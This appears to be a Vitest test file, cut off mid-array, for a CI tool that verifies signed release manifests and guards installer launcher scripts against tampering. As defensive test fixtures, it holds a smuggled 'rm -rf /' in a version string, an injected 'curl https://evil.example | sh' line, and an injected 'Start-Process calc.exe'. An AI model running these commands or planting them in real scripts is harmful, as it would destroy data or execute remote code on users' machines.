import { execFile } from "node:child_process";
import { readFileSync, statSync } from "node:fs";
import { mkdir, readFile, writeFile } from "node:fs/promises";
import path from "node:path";
import { promisify } from "node:util";

import { afterEach, describe, expect, it } from "vitest";
import YAML from "yaml";

import {
  PINNED_FILES,
  REPO_ROOT,
  type SyntheticReleaseOptions,
  buildSyntheticRelease,
  createPinFixtureHarness,
  snapshotFiles,
} from "../test-support/localmodels-pin-fixtures.ts";
import {
  DEFAULT_KIT_PUBLIC_KEY_ID,
  DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64,
  KitManifestError,
  compareKitVersion,
  isKitCompatibilityError,
  parseArgs,
  parseEd25519SpkiBase64,
  parseLocalmodelsVersion,
  runResolve,
  verifyAndValidateLocalmodelsManifest,
  verifySignedPinManifest,
} from "./localmodels-pin-resolve.mjs";

const execFileAsync = promisify(execFile);
const RESOLVE_SCRIPT = path.join(
  REPO_ROOT,
  "scripts",
  "ci",
  "localmodels-pin-resolve.mjs",
);
const SYNC_SCRIPT = path.join(
  REPO_ROOT,
  "scripts",
  "sync-install-stack-pin.mjs",
);
// Use far-future synthetic versions so createRepoFixture() tests never collide
// with real committed 0.2.x localmodels pins.
const SYNTHETIC_TARGET_VERSION = "0.99.5";
const SYNTHETIC_NEXT_PRERELEASE_VERSIONS = ["0.99.6a1", "0.99.6b2"] as const;
const SYNTHETIC_BLOCKED_PRERELEASE = "0.99.6rc1";
const SYNTHETIC_MISMATCH_VERSION = "0.99.6";

const fixtureHarness = createPinFixtureHarness();
const { createRepoFixture, startFeedServer } = fixtureHarness;

afterEach(async () => {
  await fixtureHarness.cleanup();
});

async function stageSubscriptionPins(root: string, manifest: Buffer) {
  const file = path.join(
    root,
    "apps/computer/local-daemon/internal/localmodels/subscription-lock.json",
  );
  const versions = JSON.parse(manifest.toString()).runtimeVersions;
  delete versions.pi;
  await mkdir(path.dirname(file), { recursive: true });
  await writeFile(file, JSON.stringify({ versions }));
}

function readGoMinimumRuntimeVersions(): Record<string, string> {
  const src = readFileSync(
    path.join(
      REPO_ROOT,
      "apps/computer/local-daemon/internal/provider/native/version.go",
    ),
    "utf8",
  );
  const minimums: Record<string, string> = {};
  for (const rt of ["claude", "codex", "pi"]) {
    const match = new RegExp(`"${rt}"\\s*:\\s*"([^"]+)"`).exec(src);
    if (!match?.[1]) throw new Error(`Missing ${rt} in Go MinimumVersions`);
    minimums[rt] = match[1];
  }
  return minimums;
}

describe("Shared Schema v2 vectors and Ed25519 key parity", () => {
  it("matches localmodels-active.ts, kit_manifest.go, and shared fixture keys byte-for-byte", async () => {
    const tsSource = await readFile(
      path.join(
        REPO_ROOT,
        "packages/local-installation/src/localmodels-active.ts",
      ),
      "utf8",
    );
    const goSource = await readFile(
      path.join(
        REPO_ROOT,
        "apps/computer/local-daemon/internal/localmodels/kit_manifest.go",
      ),
      "utf8",
    );
    const fixture = JSON.parse(
      await readFile(
        path.join(
          REPO_ROOT,
          "contracts/fixtures/localmodels-manifest-vectors.json",
        ),
        "utf8",
      ),
    ) as {
      productionKeyId: string;
      productionPublicKeySpkiBase64: string;
    };

    expect(tsSource).toContain(
      `DEFAULT_KIT_PUBLIC_KEY_ID = "${DEFAULT_KIT_PUBLIC_KEY_ID}"`,
    );
    expect(tsSource).toContain(`"${DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64}"`);
    expect(goSource).toContain(
      `DefaultKitPublicKeyID = "${DEFAULT_KIT_PUBLIC_KEY_ID}"`,
    );
    expect(goSource).toContain(
      `DefaultKitPublicKeySPKIBase64 = "${DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64}"`,
    );
    expect(fixture.productionKeyId).toBe(DEFAULT_KIT_PUBLIC_KEY_ID);
    expect(fixture.productionPublicKeySpkiBase64).toBe(
      DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64,
    );
  });

  it("matches every manifestCase and versionCase in contracts/fixtures/localmodels-manifest-vectors.json", async () => {
    const fixture = JSON.parse(
      await readFile(
        path.join(
          REPO_ROOT,
          "contracts/fixtures/localmodels-manifest-vectors.json",
        ),
        "utf8",
      ),
    ) as {
      keys: Record<string, string>;
      manifestCases: Array<{
        name: string;
        manifestRaw: string;
        signature: string;
        options: {
          target: string;
          lingerVersion?: string;
          daemonVersion?: string;
          maxCatalogModelsCap?: number;
          minimumRuntimeBaselines?: Record<string, string>;
        };
        expectOk: boolean;
        expectErrorCode?: string;
        expectCompatibilityError?: boolean;
        expectVersion?: string;
        expectSha256?: string;
      }>;
      versionCases: Array<{ a: string; b: string; expectCompare: number }>;
    };

    const publicKeys = Object.fromEntries(
      Object.entries(fixture.keys).map(([id, spki]) => [
        id,
        parseEd25519SpkiBase64(spki),
      ]),
    );
    const minimumRuntimeBaselines = readGoMinimumRuntimeVersions();

    for (const tc of fixture.manifestCases) {
      const opts = {
        minimumRuntimeBaselines,
        ...tc.options,
        publicKeys,
      };
      if (tc.expectOk) {
        const { manifest, kit } = verifyAndValidateLocalmodelsManifest(
          tc.manifestRaw,
          tc.signature,
          opts,
        );
        expect(manifest.version, tc.name).toBe(tc.expectVersion);
        expect(kit?.sha256, tc.name).toBe(tc.expectSha256);
      } else {
        let caught: unknown;
        try {
          verifyAndValidateLocalmodelsManifest(
            tc.manifestRaw,
            tc.signature,
            opts,
          );
        } catch (err) {
          caught = err;
        }
        expect(caught, tc.name).toBeInstanceOf(KitManifestError);
        expect((caught as KitManifestError).code, tc.name).toBe(
          tc.expectErrorCode,
        );
        expect(isKitCompatibilityError(caught), tc.name).toBe(
          tc.expectCompatibilityError,
        );
      }
    }

    for (const tc of fixture.versionCases) {
      expect(compareKitVersion(tc.a, tc.b), `${tc.a} vs ${tc.b}`).toBe(
        tc.expectCompare,
      );
    }
  });
});

describe("PEP 440 a/b/rc/dev parsing and CLI flags", () => {
  it("maps a, b, rc, and .dev identically to Go and TypeScript verifiers and rejects npm-style inputs", () => {
    expect(parseLocalmodelsVersion("0.2.5")).toEqual({
      version: "0.2.5",
      npmVersion: "0.2.5",
      isPrerelease: false,
    });
    expect(parseLocalmodelsVersion("0.2.5a1")).toEqual({
      version: "0.2.5a1",
      npmVersion: "0.2.5-a.1",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.2.5b2")).toEqual({
      version: "0.2.5b2",
      npmVersion: "0.2.5-b.2",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.2.5rc1")).toEqual({
      version: "0.2.5rc1",
      npmVersion: "0.2.5-rc.1",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.1.0.dev116")).toEqual({
      version: "0.1.0.dev116",
      npmVersion: "0.1.0-dev.116",
      isPrerelease: true,
    });

    for (const npmStyle of [
      "0.2.5-a.1",
      "0.2.5-b.2",
      "0.2.5-rc.1",
      "0.2.5-dev.1",
    ]) {
      expect(() => parseLocalmodelsVersion(npmStyle), npmStyle).toThrow(
        /PEP 440/,
      );
    }
    expect(() => parseLocalmodelsVersion("0.2.5; rm -rf /")).toThrow(
      /Invalid localmodels version/,
    );
  });

  it("validates CLI flag combinations and rejects removed/unknown flags", () => {
    const parsed = parseArgs([
      "--version",
      "0.2.5",
      "--allow-prerelease",
      "--allow-script-body-changes",
      "--dry-run",
    ]);
    expect(parsed.version).toBe("0.2.5");
    expect(parsed.allowPrerelease).toBe(true);
    expect(parsed.allowScriptBodyChanges).toBe(true);
    expect(parsed.dryRun).toBe(true);

    expect(() =>
      parseArgs(["--dry-run", "--check", "--version", "0.2.5"]),
    ).toThrow(/--dry-run cannot be combined with --check/);

    for (const removedFlag of [
      "--overlay-only",
      "--fixture-dir",
      "--base-url",
    ]) {
      expect(() => parseArgs([removedFlag]), removedFlag).toThrow(
        /Unknown option/,
      );
    }
  });
});

describe("Part 2A pin bump, script-body diff guard, and Linger range checks", () => {
  it("verifies Ed25519 manifest, updates all 11 files, syncs install scripts, and is idempotent", async () => {
    const root = await createRepoFixture(["linux-arm64"]);
    const release = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
    });
    const { baseUrl } = await startFeedServer({
      [SYNTHETIC_TARGET_VERSION]: release,
    });

    const allFixturePaths = [
      ...PINNED_FILES,
      "apps/desktop/distribution/linux-arm64.json",
    ];
    const before = await snapshotFiles(root, allFixturePaths);

    // Dry-run makes zero disk mutations.
    const dryRes = await runResolve(
      [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--dry-run",
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
      ],
      { publicKeys: release.publicKeys },
    );
    expect(dryRes.exitCode).toBe(0);
    expect(dryRes.summary?.changedFiles.length).toBe(allFixturePaths.length);
    const afterDry = await snapshotFiles(root, allFixturePaths);
    for (const rel of allFixturePaths) {
      expect(Buffer.compare(before[rel], afterDry[rel])).toBe(0);
    }

    // Apply full update reusing real scripts/sync-install-stack-pin.mjs.
    const writeRes = await runResolve(
      [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
      ],
      { publicKeys: release.publicKeys },
    );
    expect(writeRes.exitCode).toBe(0);
    expect(writeRes.summary?.scriptBodyChangedFiles).toEqual([]);

    for (const target of [
      "darwin-arm64",
      "linux-x64",
      "win32-x64",
      "linux-arm64",
    ]) {
      const updated = JSON.parse(
        await readFile(
          path.join(root, `apps/desktop/distribution/${target}.json`),
          "utf8",
        ),
      );
      expect(updated.localmodelsTool.version).toBe(SYNTHETIC_TARGET_VERSION);
      expect(updated.localmodelsTool.sha256).toBe(
        release.kitShaByTarget[target],
      );
      expect(updated.localmodelsTool.manifestSha256).toBe(
        release.manifestShaByTarget[target],
      );
      expect(updated.nativeSources.length).toBeGreaterThan(0);
    }

    const installSh = await readFile(
      path.join(root, "scripts/install/install.sh"),
      "utf8",
    );
    expect(installSh).toContain(
      `STACK_PIN_NPM_VERSION='${SYNTHETIC_TARGET_VERSION}'`,
    );
    expect(installSh).toContain(`STACK_PIN_SHA256='${release.stackShSha256}'`);

    const installPs1 = await readFile(
      path.join(root, "scripts/install/install.ps1"),
      "utf8",
    );
    expect(installPs1).toContain(
      `$script:StackPinNpmVersion = '${SYNTHETIC_TARGET_VERSION}'`,
    );
    expect(installPs1).toContain(
      `$script:StackPinSha256 = '${release.stackPs1Sha256}'`,
    );

    if (process.platform !== "win32") {
      expect(
        statSync(path.join(root, "scripts/installs/stack.sh")).mode & 0o111,
      ).not.toBe(0);
    }

    await execFileAsync(process.execPath, [
      SYNC_SCRIPT,
      "--check",
      "--root",
      root,
    ]);

    const repeatRes = await runResolve(
      [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
      ],
      { publicKeys: release.publicKeys },
    );
    expect(repeatRes.exitCode).toBe(0);
    expect(repeatRes.summary?.changedFiles).toEqual([]);

    await stageSubscriptionPins(root, release.manifestBytes);
    expect((await runResolve(["--check", "--root", root])).exitCode).toBe(0);
    expect(
      (
        await runResolve(
          [
            "--check",
            "--version",
            SYNTHETIC_TARGET_VERSION,
            "--feed-base-url",
            baseUrl,
            "--root",
            root,
          ],
          { publicKeys: release.publicKeys },
        )
      ).exitCode,
    ).toBe(0);
  });

  it("rejects stale subscription pins during the offline repository check", async () => {
    const root = await createRepoFixture();
    await stageSubscriptionPins(
      root,
      buildSyntheticRelease({ version: SYNTHETIC_TARGET_VERSION })
        .manifestBytes,
    );
    const result = await runResolve(["--check", "--root", root]);
    expect(result.exitCode).toBe(1);
    expect(result.stderr).toContain("subscription-lock.json");
  });

  it("accepts signed PEP 440 aN and bN prereleases with --allow-prerelease and passes offline --check", async () => {
    for (const preVer of SYNTHETIC_NEXT_PRERELEASE_VERSIONS) {
      const root = await createRepoFixture();
      const release = buildSyntheticRelease({
        version: preVer,
        channel: "next",
      });
      const { baseUrl } = await startFeedServer({ [preVer]: release });

      const res = await runResolve(
        [
          "--version",
          preVer,
          "--allow-prerelease",
          "--feed-base-url",
          baseUrl,
          "--root",
          root,
        ],
        { publicKeys: release.publicKeys },
      );
      expect(res.exitCode).toBe(0);
      expect(res.summary?.npmVersion).toBe(
        parseLocalmodelsVersion(preVer).npmVersion,
      );

      await stageSubscriptionPins(root, release.manifestBytes);
      const offlineCheck = await runResolve(["--check", "--root", root]);
      expect(offlineCheck.exitCode).toBe(0);
    }
  });

  it("blocks prereleases before making any HTTP requests unless --allow-prerelease is passed", async () => {
    const root = await createRepoFixture();
    const before = await snapshotFiles(root, PINNED_FILES);
    const prerelease = buildSyntheticRelease({
      version: SYNTHETIC_BLOCKED_PRERELEASE,
      channel: "next",
    });
    const { baseUrl, requests } = await startFeedServer({
      [SYNTHETIC_BLOCKED_PRERELEASE]: prerelease,
    });

    await expect(
      runResolve(
        [
          "--version",
          SYNTHETIC_BLOCKED_PRERELEASE,
          "--feed-base-url",
          baseUrl,
          "--root",
          root,
        ],
        { publicKeys: prerelease.publicKeys },
      ),
    ).rejects.toThrow(/--allow-prerelease/);
    expect(requests).toEqual([]);
    const after = await snapshotFiles(root, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(before[rel], after[rel])).toBe(0);
    }
  });

  it("fails closed on duplicate pins, duplicate targets/blocks, and disallowed bootstrap fields in stack.sh and stack.ps1 with zero writes", async () => {
    const cases: Array<{
      name: string;
      opts: SyntheticReleaseOptions;
      allowScriptBodyChanges?: boolean;
      errorPattern: RegExp;
    }> = [
      {
        name: "prepended duplicate darwin-arm64 case arm in stack.sh",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              'case "$target" in\n',
              `case "$target" in\n  darwin-arm64) manifest='${"0".repeat(64)}'; python='python/bin/python3.12' ;;\n`,
            ),
        },
        errorPattern: /Duplicate bootstrap target "darwin-arm64"/,
      },
      {
        name: "duplicate darwin-arm64 arm still fails even with --allow-script-body-changes",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              'case "$target" in\n',
              `case "$target" in\n  darwin-arm64) manifest='${"0".repeat(64)}'; python='python/bin/python3.12' ;;\n`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Duplicate bootstrap target "darwin-arm64"/,
      },
      {
        name: "non-bootstrap variable bootstrap='/bin/sh' injected in stack.sh arm",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-arm64) ",
              "  darwin-arm64) bootstrap='/bin/sh'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "bootstrap"/,
      },
      {
        name: "non-bootstrap variable kit='evil' injected in stack.sh arm",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace("  linux-x64) ", "  linux-x64) kit='evil'; "),
        },
        errorPattern: /Disallowed bootstrap field "kit"/,
      },
      {
        name: "non-bootstrap variable installed_only='1' injected in stack.sh arm",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              "  linux-arm64) ",
              "  linux-arm64) installed_only='1'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "installed_only"/,
      },
      {
        name: "non-bootstrap variable region_resolved='true' injected in stack.sh arm",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-x64) ",
              "  darwin-x64) region_resolved='true'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "region_resolved"/,
      },
      {
        name: "duplicate manifest field inside stack.sh case arm",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-arm64) ",
              `  darwin-arm64) manifest='${"a".repeat(64)}'; `,
            ),
        },
        errorPattern: /Duplicate bootstrap field "manifest"/,
      },
      {
        name: "duplicate STACK_NPM_VERSION in stack.sh",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              `STACK_NPM_VERSION='${SYNTHETIC_TARGET_VERSION}'\n`,
              `STACK_NPM_VERSION='${SYNTHETIC_TARGET_VERSION}'\nSTACK_NPM_VERSION='9.9.9'\n`,
            ),
        },
        errorPattern: /Duplicate STACK_NPM_VERSION/,
      },
      {
        name: "duplicate STACK_KIT_darwin_arm64 in stack.sh",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(
              /^(STACK_KIT_darwin_arm64='[0-9a-f]{64}')$/m,
              `$1\nSTACK_KIT_darwin_arm64='${"1".repeat(64)}'`,
            ),
        },
        errorPattern: /Duplicate STACK_KIT_darwin_arm64/,
      },
      {
        name: "duplicate runtime key in STACK_RUNTIMES of stack.sh",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) =>
            text.replace(/^(STACK_RUNTIMES='[^']+)'$/m, "$1 claude=9.9.9'"),
        },
        errorPattern: /Duplicate runtime pin "claude"/,
      },
      {
        name: "duplicate $StackNpmVersion in stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              `$StackNpmVersion = '${SYNTHETIC_TARGET_VERSION}'\n`,
              `$StackNpmVersion = '${SYNTHETIC_TARGET_VERSION}'\n$StackNpmVersion = '9.9.9'\n`,
            ),
        },
        errorPattern: /Duplicate \$StackNpmVersion/,
      },
      {
        name: "duplicate $StackKits block in stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n$StackBootstrap = @{",
              `\n$StackKits = @{\n    'win32-x64' = '${"2".repeat(64)}'\n}\n$StackBootstrap = @{`,
            ),
        },
        errorPattern: /Duplicate \$StackKits block/,
      },
      {
        name: "duplicate $StackBootstrap block in stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              "\n$StackBootstrap = @{\n}\n# <<< release pin",
            ),
        },
        errorPattern: /Duplicate \$StackBootstrap block/,
      },
      {
        name: "duplicate target key in $StackKits of stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              /^( {4}'win32-x64' = '[0-9a-f]{64}')$/m,
              `$1\n    'win32-x64' = '${"3".repeat(64)}'`,
            ),
        },
        errorPattern: /Duplicate \$StackKits target "win32-x64"/,
      },
      {
        name: "duplicate target key in $StackBootstrap of stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "$StackBootstrap = @{\n",
              `$StackBootstrap = @{\n    'darwin-arm64' = @{\n        manifest = '${"4".repeat(64)}'\n    }\n`,
            ),
        },
        errorPattern: /Duplicate \$StackBootstrap target "darwin-arm64"/,
      },
      {
        name: "duplicate field in $StackBootstrap target of stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "        modules = 'modules'\n",
              "        modules = 'modules'\n        modules = 'evil'\n",
            ),
        },
        errorPattern: /Duplicate bootstrap field "modules"/,
      },
      {
        name: "disallowed bootstrap field in $StackBootstrap target of stack.ps1",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "        modules = 'modules'\n",
              "        modules = 'modules'\n        kit = 'evil'\n",
            ),
        },
        errorPattern: /Disallowed bootstrap field "kit"/,
      },
      {
        name: "extra statement injection inside stack.ps1 # >>> release pin",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              "\nStart-Process calc.exe\n# <<< release pin",
            ),
        },
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "case-insensitive / scoped PowerShell $stackkits override still fails even with --allow-script-body-changes",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              `\n$script:stackkits = @{ 'win32-x64' = '${"5".repeat(64)}' }\n# <<< release pin`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "brace-delimited PowerShell ${StackKits} override still fails even with --allow-script-body-changes",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackPs1Text: (text) =>
            text.replace(
              "\n# <<< release pin",
              `\n\${StackKits} = @{}\n# <<< release pin`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Unexpected syntax inside # >>> release pin/,
      },
      {
        name: "stray managed region marker in stack.sh",
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateStackShText: (text) => `${text}# >>> release pin\n`,
        },
        errorPattern: /Unexpected stray managed marker/,
      },
    ];

    for (const tc of cases) {
      const root = await createRepoFixture();
      const before = await snapshotFiles(root, PINNED_FILES);
      const bundle = buildSyntheticRelease(tc.opts);
      const { baseUrl } = await startFeedServer({
        [SYNTHETIC_TARGET_VERSION]: bundle,
      });
      const args = [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
        ...(tc.allowScriptBodyChanges ? ["--allow-script-body-changes"] : []),
      ];

      await expect(
        runResolve(args, { publicKeys: bundle.publicKeys }),
        `case: ${tc.name}`,
      ).rejects.toThrow(tc.errorPattern);

      const after = await snapshotFiles(root, PINNED_FILES);
      for (const rel of PINNED_FILES) {
        expect(Buffer.compare(before[rel], after[rel]), tc.name).toBe(0);
      }
    }
  });

  it("fails closed on unauthenticated launcher body changes (even with matching release.json digest) unless --allow-script-body-changes is passed", async () => {
    // 1. Tampered stack.sh body outside pin/bootstrap blocks (origin updated release.json to match).
    const shRoot = await createRepoFixture();
    const shBefore = await snapshotFiles(shRoot, PINNED_FILES);
    const shTampered = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
      appendStackShBodyWithMatchingDigest: "curl https://evil.example | sh",
    });
    const shServer = await startFeedServer({
      [SYNTHETIC_TARGET_VERSION]: shTampered,
    });

    await expect(
      runResolve(
        [
          "--version",
          SYNTHETIC_TARGET_VERSION,
          "--feed-base-url",
          shServer.baseUrl,
          "--root",
          shRoot,
        ],
        { publicKeys: shTampered.publicKeys },
      ),
    ).rejects.toThrow(/allow-script-body-changes/);
    const shAfterFail = await snapshotFiles(shRoot, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(shBefore[rel], shAfterFail[rel])).toBe(0);
    }

    // Opting in with --allow-script-body-changes succeeds and records the changed script.
    const shAllowed = await runResolve(
      [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--allow-script-body-changes",
        "--feed-base-url",
        shServer.baseUrl,
        "--root",
        shRoot,
      ],
      { publicKeys: shTampered.publicKeys },
    );
    expect(shAllowed.exitCode).toBe(0);
    expect(shAllowed.summary?.scriptBodyChangedFiles).toEqual([
      "scripts/installs/stack.sh",
    ]);

    // 2. Tampered stack.ps1 body outside pin block fails closed unless opted in.
    const psRoot = await createRepoFixture();
    const psBefore = await snapshotFiles(psRoot, PINNED_FILES);
    const psTampered = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
      appendStackPs1BodyWithMatchingDigest: "Write-Host 'changed-body'",
    });
    const psServer = await startFeedServer({
      [SYNTHETIC_TARGET_VERSION]: psTampered,
    });
    await expect(
      runResolve(
        [
          "--version",
          SYNTHETIC_TARGET_VERSION,
          "--feed-base-url",
          psServer.baseUrl,
          "--root",
          psRoot,
        ],
        { publicKeys: psTampered.publicKeys },
      ),
    ).rejects.toThrow(/scripts\/installs\/stack\.ps1 changed outside/);
    const psAfterFail = await snapshotFiles(psRoot, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(psBefore[rel], psAfterFail[rel])).toBe(0);
    }

    // 3. Injected shell command hidden INSIDE # >>> release pin also fails closed!
    const pinInjectRoot = await createRepoFixture();
    const pinInjected = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
      injectLineInStackShPinBlock: "curl https://evil.example | sh",
    });
    const pinInjectServer = await startFeedServer({
      [SYNTHETIC_TARGET_VERSION]: pinInjected,
    });
    await expect(
      runResolve(
        [
          "--version",
          SYNTHETIC_TARGET_VERSION,
          "--feed-base-url",
          pinInjectServer.baseUrl,
          "--root",
          pinInjectRoot,
        ],
        { publicKeys: pinInjected.publicKeys },
      ),
    ).rejects.toThrow(/Unexpected syntax inside # >>> release pin/);

    // Even when opted into --allow-script-body-changes, an unexpected statement
    // inside # >>> release pin still records the launcher in scriptBodyChangedFiles.
    const pinInjectAllowed = await runResolve(
      [
        "--version",
        SYNTHETIC_TARGET_VERSION,
        "--allow-script-body-changes",
        "--feed-base-url",
        pinInjectServer.baseUrl,
        "--root",
        pinInjectRoot,
      ],
      { publicKeys: pinInjected.publicKeys },
    );
    expect(pinInjectAllowed.exitCode).toBe(0);
    expect(pinInjectAllowed.summary?.scriptBodyChangedFiles).toEqual([
      "scripts/installs/stack.sh",
    ]);
  });

  it("enforces maxLingerVersion >= minLingerVersion and lingerVersion range checks", async () => {
    const inverted = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
      minLingerVersion: "0.3.0",
      maxLingerVersion: "0.2.9",
    });
    expect(() =>
      verifySignedPinManifest(
        inverted.manifestBytes,
        inverted.manifestSignature!,
        {
          expectedVersion: SYNTHETIC_TARGET_VERSION,
          publicKeys: inverted.publicKeys,
        },
      ),
    ).toThrow(/maxLingerVersion < minLingerVersion/);

    const ranged = buildSyntheticRelease({
      version: SYNTHETIC_TARGET_VERSION,
      minLingerVersion: "0.2.4",
      maxLingerVersion: "0.2.9",
    });
    expect(() =>
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: SYNTHETIC_TARGET_VERSION,
        lingerVersion: "0.2.3",
        publicKeys: ranged.publicKeys,
      }),
    ).toThrow(/incompatible_linger_version/);
    expect(() =>
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: SYNTHETIC_TARGET_VERSION,
        lingerVersion: "0.2.10",
        publicKeys: ranged.publicKeys,
      }),
    ).toThrow(/incompatible_linger_version/);
    expect(
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: SYNTHETIC_TARGET_VERSION,
        lingerVersion: "0.2.4",
        publicKeys: ranged.publicKeys,
      }).version,
    ).toBe(SYNTHETIC_TARGET_VERSION);
    expect(
      verifySignedPinManifest(ranged.manifestBytes, ranged.manifestSignature!, {
        expectedVersion: SYNTHETIC_TARGET_VERSION,
        lingerVersion: "0.2.9",
        publicKeys: ranged.publicKeys,
      }).version,
    ).toBe(SYNTHETIC_TARGET_VERSION);
  });

  it("fails closed with zero partial writes on cryptographic, schema, compatibility, and release consistency failures", async () => {
    const cases: Array<{
      name: string;
      requestedVersion: string;
      opts: SyntheticReleaseOptions;
      errorPattern: RegExp;
    }> = [
      {
        name: "tampered manifest bytes",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          tamperManifestBytesAfterSign: true,
        },
        errorPattern: /invalid_signature/,
      },
      {
        name: "bad Ed25519 signature",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, badSignature: true },
        errorPattern: /invalid_signature/,
      },
      {
        name: "missing manifest.json.sig",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, omitSignature: true },
        errorPattern: /HTTP 404/,
      },
      {
        name: "unknown keyId",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          keyId: "untrusted-key-2099",
        },
        errorPattern: /unknown_key_id/,
      },
      {
        name: "unsupported schema",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, schema: 3 },
        errorPattern: /unsupported_schema/,
      },
      {
        name: "unsupported cliContract major",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, cliContract: "3.0" },
        errorPattern: /cliContract major 4/,
      },
      {
        name: "unsupported archiveLayout",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          archiveLayout: "npm-package-v1",
        },
        errorPattern: /pythonRuntime is not allowed|archiveLayout/,
      },
      {
        name: "mismatched version inside signed manifest",
        requestedVersion: SYNTHETIC_MISMATCH_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION },
        errorPattern: /does not match requested "0\.99\.6"/,
      },
      {
        name: "non-stable channel without --allow-prerelease",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, channel: "next" },
        errorPattern: /--allow-prerelease/,
      },
      {
        name: "missing launchers object in release.json",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: { version: SYNTHETIC_TARGET_VERSION, omitLaunchers: true },
        errorPattern: /release\.json launchers object is required/,
      },
      {
        name: "stack.sh digest mismatch against release.json",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          tamperStackShDigestMismatch: true,
        },
        errorPattern: /Fetched stack\.sh SHA-256.*!= release\.json/,
      },
      {
        name: "non-object runtimes in release.json",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateRelease: (rel) => {
            rel.runtimes = "not-an-object";
          },
        },
